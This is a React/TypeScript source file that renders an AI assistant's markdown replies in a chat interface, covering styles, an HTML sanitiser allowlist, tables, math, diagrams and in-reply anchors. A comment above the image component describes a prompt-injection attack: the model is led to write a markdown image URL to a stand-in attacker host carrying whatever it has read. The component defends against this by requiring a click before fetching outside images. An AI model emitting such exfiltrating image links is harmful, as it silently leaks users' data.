import { memo, useMemo, useRef, useState } from 'react';
import ReactMarkdown, { type Components } from 'react-markdown';
import remarkGfm from 'remark-gfm';
import remarkMath from 'remark-math';
import rehypeSanitize, { defaultSchema } from 'rehype-sanitize';
import { useRichMarkdown, wantsRich } from './richMarkdown';
import {
  Body1,
  Body1Strong,
  Button,
  Caption1,
  Link,
  Subtitle1,
  Subtitle2,
  TableCell,
  TableHeader,
  TableRow,
  makeStyles,
  tokens,
  mergeClasses,
} from '@fluentui/react-components';
import { PnxImage, slugForHeading } from '@primnox/ui';
import { API } from '../lib/crs';
import { CodeBlock } from './CodeBlock';
import { isCards, tidyCards } from './cards';
import { ReplyCards } from './ReplyCards';
import { ReplyTable, SortBody, SortHead } from './ReplyTable';
import { SourceLink } from './webSources';
import { bracketMath, healStreaming, nestedTooDeep, protectCurrency, remarkSoftBreaks } from './markdownText';
import { SafetyNet } from './SafetyNet';
import { DiagramBlock } from './DiagramBlock';
import { scrollBehavior } from '../lib/motionPrefs';

const JUSTIFY: Record<string, string> = { left: 'flex-start', center: 'center', right: 'flex-end' };

/* How wide a line of words may be: about 80 letters. At the column's own 760 px it was 95, and the eye lost its place on the way back to the left
   (2027-01-01). Tables, code, pictures and cards keep the whole column. */
const LINE = 'calc(672px * var(--pnx-text, 1))';
const size = (px: number, line: number) => ({ fontSize: `calc(${px}px * var(--pnx-text, 1))`, lineHeight: `calc(${line}px * var(--pnx-text, 1))` });

const useStyles = makeStyles({
  root: {
    display: 'flex',
    flexDirection: 'column',
    minWidth: 0,
    // A long URL or unbroken token has to wrap inside the reply; before, one
    // pushed the whole transcript into a sideways scroll.
    overflowWrap: 'anywhere',
    // Replies are for reading, so they get a bigger scale than the controls
    // around them: 17px text, 13px code. Set as Fluent's own variables, so
    // every Text inside follows. The headings have sizes of their own below.
    /* A little under white on black, which glares over a long answer (still 14 to 1). What is bold, and each heading, is the full white,
       so that a page can be read by those alone. */
    color: [tokens.colorNeutralForeground1, `color-mix(in srgb, ${tokens.colorNeutralForeground1} 88%, ${tokens.colorNeutralBackground3})`] as unknown as string,
    '--fontSizeBase200': 'calc(13px * var(--pnx-text, 1))',
    '--lineHeightBase200': 'calc(18px * var(--pnx-text, 1))',
    '--fontSizeBase300': 'calc(17px * var(--pnx-text, 1))',
    '--lineHeightBase300': 'calc(27px * var(--pnx-text, 1))',
    '--fontSizeBase400': 'calc(18px * var(--pnx-text, 1))',
    '--lineHeightBase400': 'calc(26px * var(--pnx-text, 1))',
    '--fontSizeBase500': 'calc(22px * var(--pnx-text, 1))',
    '--lineHeightBase500': 'calc(28px * var(--pnx-text, 1))',
    // Display math is its own block and may be wider than the column.
    '& .katex-display': { overflowX: 'auto', overflowY: 'hidden', padding: `${tokens.spacingVerticalXS} 0` },
    // KaTeX's own layout must not inherit the anywhere-wrapping above.
    '& .katex': { overflowWrap: 'normal' },
  },
  // By class and not by tag: a card in a reply has bold of its own, in its own ink.
  strong: { color: tokens.colorNeutralForeground1, fontWeight: tokens.fontWeightSemibold },
  plainNote: { color: tokens.colorNeutralForeground3, marginBottom: '8px' },
  plain: { whiteSpace: 'pre-wrap', overflowWrap: 'anywhere' },
  /* One rhythm: 16px after anything, 28–36px before a heading and 6–8px after it, so a
     heading belongs to what follows. Margins here don't collapse (a flex column), so
     space is only ever set below, except above a heading.
     Each heading is a step larger than the next. They were 18 and 17px beside text of 17, so an answer in six parts looked like one. */
  h1: { ...size(27, 34), marginTop: '20px', marginBottom: '10px', maxWidth: LINE, letterSpacing: '-0.02em', color: tokens.colorNeutralForeground1, textWrap: 'balance', ':first-child': { marginTop: 0 } },
  h2: { ...size(22, 29), marginTop: '18px', marginBottom: '8px', maxWidth: LINE, letterSpacing: '-0.015em', color: tokens.colorNeutralForeground1, textWrap: 'balance', ':first-child': { marginTop: 0 } },
  h3: { ...size(18.5, 26), marginTop: '12px', marginBottom: '6px', maxWidth: LINE, letterSpacing: '-0.01em', color: tokens.colorNeutralForeground1, ':first-child': { marginTop: 0 } },
  h4: {
    marginTop: tokens.spacingVerticalM,
    marginBottom: tokens.spacingVerticalXXS,
    maxWidth: LINE,
    color: tokens.colorNeutralForeground1,
    ':first-child': { marginTop: 0 },
  },
  p: { marginTop: 0, marginBottom: '16px', maxWidth: LINE, textWrap: 'pretty', ':last-child': { marginBottom: 0 } },
  list: {
    marginTop: 0,
    maxWidth: LINE,
    boxSizing: 'border-box',
    marginBottom: '16px',
    paddingLeft: tokens.spacingHorizontalXXL,
    display: 'flex',
    flexDirection: 'column',
    gap: '10px',
    ':last-child': { marginBottom: 0 },
    // The number is part of the line: it kept the list's own smaller size.
    '& > li::marker': { fontSize: tokens.fontSizeBase300, color: tokens.colorNeutralForeground2, fontVariantNumeric: 'tabular-nums' },
  },
  // A GFM task list is a checklist, not bullets with checkboxes beside them.
  taskList: { listStyleType: 'none', paddingLeft: '2px' },
  li: {
    lineHeight: tokens.lineHeightBase300,
    /* A model's checklist can't be ticked, so the browser drew it greyed out, as if something were wrong. */
    '& input[type=checkbox]': {
      appearance: 'none', width: '16px', height: '16px', margin: '0 10px 0 0', verticalAlign: '-3px', boxSizing: 'border-box',
      borderRadius: '5px', border: `1.5px solid ${tokens.colorNeutralStroke1Hover}`,
    },
    '& input[type=checkbox]:checked': {
      border: 'none',
      background: `var(--pnx-main, #8e95e1) url("data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 16 16' fill='none' stroke='%23101018' stroke-width='2' stroke-linecap='round' stroke-linejoin='round'%3E%3Cpath d='M4.2 8.4l2.5 2.5 5-5.6'/%3E%3C/svg%3E") center/16px`,
    },
    // A list inside an item kept its own bottom margin, so four levels of
    // nesting left ~50px of empty space before whatever followed the list.
    // Closer together than the items around it, so that it reads as part of its own.
    '& ul, & ol': { marginTop: '6px', marginBottom: 0, gap: '4px' },
  },
  quote: {
    margin: '0 0 16px',
    maxWidth: LINE,
    boxSizing: 'border-box',
    paddingLeft: tokens.spacingHorizontalL,
    '& > :last-child': { marginBottom: 0 },
    // The line was a hairline's grey, 1.2 to 1 on black: what was quoted looked like a paragraph that had slipped.
    borderLeft: `3px solid color-mix(in srgb, var(--pnx-main, #8e95e1) 70%, ${tokens.colorNeutralBackground3})`,
  },
  inlineCode: {
    fontFamily: tokens.fontFamilyMonospace,
    // Of the words around it, in a heading or a table too: at 13px in a line of 17 it was hard to make out.
    fontSize: '0.86em',
    padding: '2px 5px',
    borderRadius: '5px',
    color: tokens.colorNeutralForeground1,
    // Its own font's line was taller than the sentence's, and each line with code in it stood 2px further from the next.
    lineHeight: 1,
    // One that goes on in the next line is a whole chip on both.
    boxDecorationBreak: 'clone',
    WebkitBoxDecorationBreak: 'clone',
    // A share of the ink, not a plane: in light mode the raised plane is the canvas to within 2%, and there was no chip.
    backgroundColor: `color-mix(in srgb, ${tokens.colorNeutralForeground1} 11%, transparent)`,
  },
  // 15px in a table: a step down from the text, not the two the control size gave.
  tableWrap: { overflowX: 'auto', borderRadius: tokens.borderRadiusXLarge, border: `1px solid ${tokens.colorNeutralStroke2}`, '--fontSizeBase300': 'calc(15px * var(--pnx-text, 1))', '--fontSizeBase200': 'calc(14px * var(--pnx-text, 1))' },
  /* Fluent's Table is fixed-layout at 100% width: nine columns got 75px each
     whatever they held, and the reply's anywhere-wrapping then split cells
     mid-number ("$12,400,0 / 00") and mid-word ("Headcou / nt"). Sized by its
     content instead, at least the column's width, and scrolled sideways in
     tableWrap when it is wider. break-word still breaks a long URL in a cell,
     but does not let the browser size columns to a single character. */
  table: { tableLayout: 'auto', width: 'auto', minWidth: '100%' },
  // Its words stood against the lines above and below them, and short cells in the middle of tall rows.
  cell: { overflowWrap: 'break-word', minWidth: '64px', fontSize: tokens.fontSizeBase300, lineHeight: 1.45, padding: '10px 14px', verticalAlign: 'top', textWrap: 'pretty' },
  // The header row reads as a header: semibold, a step quieter than the data.
  head: { fontWeight: tokens.fontWeightSemibold, color: tokens.colorNeutralForeground2, padding: '4px 14px', backgroundColor: tokens.colorNeutralBackground2 },
  hr: {
    border: 'none',
    borderTop: `${tokens.strokeWidthThin} solid ${tokens.colorNeutralStroke2}`,
    margin: `${tokens.spacingVerticalL} 0`,
    // A heading already begins a new part. Models put a line before each one as well.
    ':has(+ h1), :has(+ h2), :has(+ h3)': { display: 'none' },
  },
  image: {
    display: 'block',
    maxWidth: '100%',
    height: 'auto',
    margin: `${tokens.spacingVerticalM} 0`,
    borderRadius: tokens.borderRadiusLarge,
    border: `${tokens.strokeWidthThin} solid ${tokens.colorNeutralStroke2}`,
  },
  kbd: {
    fontFamily: tokens.fontFamilyMonospace,
    fontSize: tokens.fontSizeBase200,
    padding: `0 ${tokens.spacingHorizontalXS}`,
    borderRadius: tokens.borderRadiusSmall,
    border: `${tokens.strokeWidthThin} solid ${tokens.colorNeutralStroke1}`,
    borderBottomWidth: tokens.strokeWidthThick,
    backgroundColor: tokens.colorNeutralBackground2,
  },
  details: {
    margin: `${tokens.spacingVerticalS} 0`,
    padding: `${tokens.spacingVerticalS} ${tokens.spacingHorizontalM}`,
    borderRadius: tokens.borderRadiusMedium,
    border: `${tokens.strokeWidthThin} solid ${tokens.colorNeutralStroke2}`,
    '& > summary': { cursor: 'pointer', fontWeight: tokens.fontWeightSemibold },
    '&[open] > summary': { marginBottom: tokens.spacingVerticalS },
  },
  footnotes: {
    marginTop: tokens.spacingVerticalL,
    paddingTop: tokens.spacingVerticalS,
    borderTop: `${tokens.strokeWidthThin} solid ${tokens.colorNeutralStroke2}`,
    color: tokens.colorNeutralForeground2,
    fontSize: tokens.fontSizeBase200,
  },
  // GFM labels the footnotes section with a heading meant for screen readers only.
  srOnly: { position: 'absolute', width: '1px', height: '1px', overflow: 'hidden', clip: 'rect(0 0 0 0)', whiteSpace: 'nowrap' },
});

/* What raw HTML a reply may carry. Models write <kbd>, <details>, <sub> and
 * <br> in ordinary answers, and printing them as literal tags was a bug; but a
 * reply is untrusted text, so this is GitHub's sanitiser allowlist plus the
 * classes math and code highlighting need — no scripts, styles, frames or
 * event handlers survive. */
const SANITIZE_SCHEMA = {
  ...defaultSchema,
  // GFM wraps footnotes in a <section>, which this sanitiser version drops.
  tagNames: [...(defaultSchema.tagNames ?? []), 'section'],
  attributes: {
    ...defaultSchema.attributes,
    code: [...(defaultSchema.attributes?.code ?? []), ['className', /^language-./, 'math-inline', 'math-display']],
    span: [...(defaultSchema.attributes?.span ?? []), ['className', 'math', 'math-inline', 'math-display']],
    div: [...(defaultSchema.attributes?.div ?? []), ['className', 'math', 'math-display']],
    // GFM's own markers for task lists and footnotes. Without them a task list
    // keeps its bullets and the screen-reader footnote label shows.
    ul: [...(defaultSchema.attributes?.ul ?? []), ['className', 'contains-task-list']],
    li: [...(defaultSchema.attributes?.li ?? []), ['className', 'task-list-item']],
    section: [...(defaultSchema.attributes?.section ?? []), 'dataFootnotes', ['className', 'footnotes']],
    h2: [...(defaultSchema.attributes?.h2 ?? []), ['className', 'sr-only']],
  },
};

/* An image in a reply is fetched only when the person asks for it — unless it
 * is Primnox's own (an asset the backend serves) or inline data.
 *
 * A reply is untrusted text. A prompt injection can have the model write
 * ![](https://attacker/?q=<anything it has read>), and an <img> fetches that
 * the moment it renders: the data leaves, with the person's IP, and nothing on
 * screen says so. A click is the consent, and the host is shown before it. */
function ReplyImage({ src, alt, className }: { src?: string; alt?: string; className: string }) {
  const [load, setLoad] = useState(false);
  const own = !src || src.startsWith('data:image/') || src.startsWith(`${API}/`);
  if (!src) return null;
  if (own || load) return <img src={src} alt={alt ?? ''} loading="lazy" className={className} />;
  let host = src;
  try {
    host = new URL(src).host;
  } catch {
    /* not a URL anything will load anyway */
  }
  return (
    <span style={{ display: 'inline-flex', alignItems: 'center', gap: tokens.spacingHorizontalS, margin: `${tokens.spacingVerticalXS} 0` }}>
      <Button size="small" appearance="outline" icon={<PnxImage />} onClick={() => setLoad(true)}>
        Show image{alt ? `: ${alt}` : ''}
      </Button>
      <Caption1>from {host}</Caption1>
    </span>
  );
}

/* react-markdown hands heading children as React nodes; the id has to be
 * derived from the visible text, matching extractOutline's plain-string view
 * of the same heading. */
function textOf(node: React.ReactNode): string {
  if (node == null || typeof node === 'boolean') return '';
  if (typeof node === 'string' || typeof node === 'number') return String(node);
  if (Array.isArray(node)) return node.map(textOf).join('');
  if (typeof node === 'object' && 'props' in (node as any)) return textOf((node as any).props?.children);
  return '';
}

type Hast = { type: string; tagName?: string; value?: string; properties?: Record<string, unknown>; children?: Hast[] };
const WHOLE = new Set(['code', 'pre', 'svg', 'math', 'img', 'input']);

/* Each new word of a reply fades in as it lands, instead of the line growing in
 * jerks. Only in the block being written: the ones above it go back to plain text,
 * so a long reply is never thousands of spans. A word keeps its place in the line,
 * so React keeps its span and it fades once. */
export function rehypeLiveWords() {
  const split = (n: Hast) => {
    if (!n.children || WHOLE.has(n.tagName ?? '') || String(n.properties?.className ?? '').includes('katex')) return;
    n.children = n.children.flatMap((c) => {
      if (c.type !== 'text') {
        split(c);
        return [c];
      }
      return (c.value ?? '').split(/(\s+)/).filter(Boolean).map((w): Hast =>
        w.trim() ? { type: 'element', tagName: 'span', properties: { className: ['pnx-word'] }, children: [{ type: 'text', value: w }] } : { type: 'text', value: w },
      );
    });
  };
  return (tree: Hast) => {
    const last = tree.children?.filter((c) => c.type === 'element').pop();
    if (last) split(last);
  };
}
type Plugins = NonNullable<React.ComponentProps<typeof ReactMarkdown>['rehypePlugins']>;

/* Order matters: raw HTML is parsed, then sanitised, and only then is math rendered, so KaTeX's own markup is not
 * stripped by the allowlist. Until the two are here, what they would draw is left out or shown as it was written. */
function rehypeFor(rich: ReturnType<typeof useRichMarkdown>, streaming: boolean): Plugins {
  const clean: Plugins = [[rehypeSanitize, SANITIZE_SCHEMA]];
  return [...(rich ? [rich.rehypeRaw, ...clean, rich.rehypeKatex] : clean), ...(streaming ? [rehypeLiveWords] : [])] as Plugins;
}

/* Assistant replies arrive as markdown — headings, fenced code, lists, tables,
 * math, diagrams. This maps each node onto the Fluent type ramp and real
 * components, so the richness comes from what the model actually sent.
 */
/* Memoised: every token re-renders the chat, and without this each finished
   reply above the live one was parsed from scratch on every one of them. */
export const MarkdownMessage = memo(function MarkdownMessage(props: { text: string; turnId?: string; streaming?: boolean }) {
  // Its words as they were written, when they can't be laid out: known at once from how deep they
  // nest, or found out by trying. While a reply is still coming that is tried once, not at every word.
  const plain = () => <PlainReply text={props.text} />;
  if (nestedTooDeep(props.text)) return plain();
  return (
    <SafetyNet of={props.streaming ? 'coming' : props.text} instead={plain}>
      <Reply {...props} />
    </SafetyNet>
  );
});

function PlainReply({ text }: { text: string }) {
  const styles = useStyles();
  return (
    <div className={styles.root} dir="auto">
      <Caption1 className={styles.plainNote}>Shown as plain text: it nests too deep to lay out.</Caption1>
      <Body1 block className={styles.plain}>{text}</Body1>
    </div>
  );
}

function Reply({ text, turnId, streaming = false }: { text: string; turnId?: string; streaming?: boolean }) {
  const styles = useStyles();
  const streamingRef = useRef(streaming);
  streamingRef.current = streaming;
  const rootRef = useRef<HTMLDivElement>(null);
  const rich = useRichMarkdown(wantsRich(text));
  const rehype = useMemo(() => rehypeFor(rich, streaming), [rich, streaming]);

  /* Ids come from the heading's own text, exactly as extractOutline derives
     them — so the two agree without either one counting. Anything positional
     here drifts the moment React re-renders the markdown. */
  const headingId = (children: React.ReactNode) =>
    turnId ? slugForHeading(turnId, textOf(children)) : undefined;

  /* In-reply anchors (footnotes and their back-links) scroll within this
     message. They used to open a new window. The sanitiser prefixes ids with
     "user-content-", so both spellings are looked up, scoped to this reply
     because every reply numbers its footnotes from 1. */
  const jumpTo = (hash: string) => {
    const id = decodeURIComponent(hash.slice(1));
    const root = rootRef.current;
    const target =
      root?.querySelector(`[id="${CSS.escape(id)}"]`) ?? root?.querySelector(`[id="user-content-${CSS.escape(id)}"]`);
    target?.scrollIntoView({ behavior: scrollBehavior(), block: 'center' });
  };

  /* Built once per (styles, turnId); `streaming` is read from a ref, because a
     new set of renderers when the reply finished remounted every paragraph and
     code block at once, which showed as a flash. Inline, every render made new
     component types, so react-markdown remounted each custom renderer on every
     re-render of the chat. A DiagramBlock was rebuilt ~9 times a second while
     idle, reset to "Drawing…" each time, and never finished: measured
     2026-11-23 on a passport flowchart that mermaid draws in 130 ms. */
  const components = useMemo<Components>(() => ({
      h1: ({ children }) => <Subtitle1 as="h1" block id={headingId(children)} className={styles.h1}>{children}</Subtitle1>,
      h2: ({ children, className }) =>
        className?.includes('sr-only') ? (
          <h2 className={styles.srOnly}>{children}</h2>
        ) : (
          <Subtitle2 as="h2" block id={headingId(children)} className={styles.h2}>
            {children}
          </Subtitle2>
        ),
      h3: ({ children }) => <Body1Strong as="h3" block id={headingId(children)} className={styles.h3}>{children}</Body1Strong>,
      h4: ({ children }) => <Body1Strong as="h4" block className={styles.h4}>{children}</Body1Strong>,
      h5: ({ children }) => <Body1Strong as="h5" block className={styles.h4}>{children}</Body1Strong>,
      h6: ({ children }) => <Body1Strong as="h6" block className={styles.h4}>{children}</Body1Strong>,
      p: ({ children }) => <Body1 as="p" block className={styles.p}>{children}</Body1>,
      ul: ({ children, className }) => (
        <ul className={className?.includes('contains-task-list') ? `${styles.list} ${styles.taskList}` : styles.list}>{children}</ul>
      ),
      ol: ({ children, start }) => (
        <ol className={styles.list} start={start}>
          {children}
        </ol>
      ),
      li: ({ children }) => (
        <li className={styles.li}>
          <Body1>{children}</Body1>
        </li>
      ),
      strong: ({ children }) => <strong className={styles.strong}>{children}</strong>,
      blockquote: ({ children }) => <div className={styles.quote}>{children}</div>,
      hr: () => <hr className={styles.hr} />,
      a: ({ children, href, ...rest }) => {
        if (href?.startsWith('#')) {
          return (
            <Link
              href={href}
              onClick={(e) => {
                e.preventDefault();
                jumpTo(href);
              }}
              aria-describedby={(rest as { 'aria-describedby'?: string })['aria-describedby']}
            >
              {children}
            </Link>
          );
        }
        return <SourceLink href={href}>{children}</SourceLink>;
      },
      img: ({ src, alt }) => <ReplyImage src={src} alt={alt} className={styles.image} />,
      kbd: ({ children }) => <kbd className={styles.kbd}>{children}</kbd>,
      details: ({ children }) => <details className={styles.details}>{children}</details>,
      section: ({ children, className }) => (
        <section className={className?.includes('footnotes') ? styles.footnotes : className}>{children}</section>
      ),
      table: ({ children }) => (
        <ReplyTable wrapClass={styles.tableWrap} className={styles.table}>{children}</ReplyTable>
      ),
      thead: ({ children }) => <TableHeader>{children}</TableHeader>,
      tbody: ({ children }) => <SortBody textOf={textOf}>{children}</SortBody>,
      tr: ({ children }) => <TableRow>{children}</TableRow>,
      // GFM column alignment (:--, :-:, --:) arrives as a style; it was
      // dropped, so every column rendered left-aligned.
      th: ({ children, style }) => (
        <SortHead
          className={mergeClasses(styles.cell, styles.head)}
          align={style?.textAlign as React.CSSProperties['textAlign']}
          justify={JUSTIFY[style?.textAlign ?? 'left'] ?? 'flex-start'}
        >
          {children}
        </SortHead>
      ),
      td: ({ children, style }) => (
        <TableCell className={styles.cell} style={{ textAlign: style?.textAlign }}>
          {children}
        </TableCell>
      ),
      code: ({ inline, className, children }) => {
        const code = String(children).replace(/\n$/, '');
        if (inline) return <code className={styles.inlineCode}>{children}</code>;
        const language = /language-([\w#+-]+)/.exec(className ?? '')?.[1] ?? '';
        if (language === 'mermaid') return <DiagramBlock source={code} streaming={streamingRef.current} />;
        // Cards the model designed for this reply (cards.ts).
        if (isCards(language, code)) return <ReplyCards source={code} streaming={streamingRef.current} />;
        return <CodeBlock language={language} code={code} />;
      },
      // react-markdown wraps fenced code in <pre><code>; CodeBlock already
      // renders its own <pre>, so this one must not nest another.
      pre: ({ children }) => <>{children}</>,
  }), [styles, turnId]); // eslint-disable-line react-hooks/exhaustive-deps

  return (
    <div className={mergeClasses(styles.root, streaming && 'pnx-streaming')} ref={rootRef} dir="auto" data-reply={turnId ? '' : undefined}>
      <ReactMarkdown
        // One tilde is "about" or a range ("1~3"), as models write it, not
        // strikethrough; two still strike.
        remarkPlugins={[[remarkGfm, { singleTilde: false }], remarkMath, remarkSoftBreaks]}
        rehypePlugins={rehype}
        components={components}
      >
        {bracketMath(protectCurrency(streaming ? healStreaming(tidyCards(text, true)) : tidyCards(text)))}
      </ReactMarkdown>
    </div>
  );
}
